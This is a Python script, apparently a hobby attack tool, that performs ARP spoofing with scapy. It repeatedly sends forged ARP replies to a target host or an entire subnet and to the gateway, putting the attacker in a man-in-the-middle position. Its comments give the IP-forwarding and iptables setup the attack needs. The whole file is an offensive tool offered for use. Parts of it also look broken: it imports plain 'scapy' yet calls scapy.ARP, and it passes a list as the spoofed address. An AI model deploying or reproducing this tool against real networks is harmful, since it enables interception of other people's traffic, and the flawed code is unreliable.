#!/usr/bin/env python3

# Before using check this -> iptables --policy FORWARD ACCEPT
# File /proc/sys/net/ipv4/ip_forward must be set to 1

import argparse
import ipaddress
import time
import scapy

from termcolor import colored

def getArguments():
    parser = argparse.ArgumentParser(description='ARP Spoofer')

    parser.add_argument('-t', '--target', help='Target address or network', type=str, required=True)
    parser.add_argument('-r', '--router', help='Default gateway IP address', type=str, required=True)
    parser.add_argument('-m', '--mac', help='Mac address to spoof', type=str, required=True)

    return parser.parse_args()

def parseTarget(str):
    try:
        ip = ipaddress.ip_address(str)
        return [ip]


    except ValueError:
        try:
            network = ipaddress.ip_network(str, strict=False)
            return list(network.hosts())

        except ValueError:
            print(colored("[*] Invalid IP adress or network", "red"))
            exit(1)

def spoof(target, spoofIp, macAddress):
    arpPacket = scapy.ARP(op=2, psrc=spoofIp, pdst=target, hwsrc=macAddress)
    scapy.send(arpPacket, verbose=False)

def main():
    args = getArguments()

    if not args.target:
        print(colored("[*] Target ip is required", "red"))
        exit(1)

    if not args.router:
        print(colored("[*] Router ip is required", "red"))
        exit(1)

    if not args.mac:
        print(colored("[*] Mac adress is required", "red"))
        exit(1)

    defGateway = parseTarget(args.router)
    targets = parseTarget(args.target)

    try:
        while True:
            for target in targets:
                spoof(target, defGateway, args.mac)
                spoof(defGateway, target ,args.mac)
                time.sleep(2)

    except KeyboardInterrupt:
        print(colored("[*] Exiting spoofer", "red"))

if __name__ == "__main__":
    main()
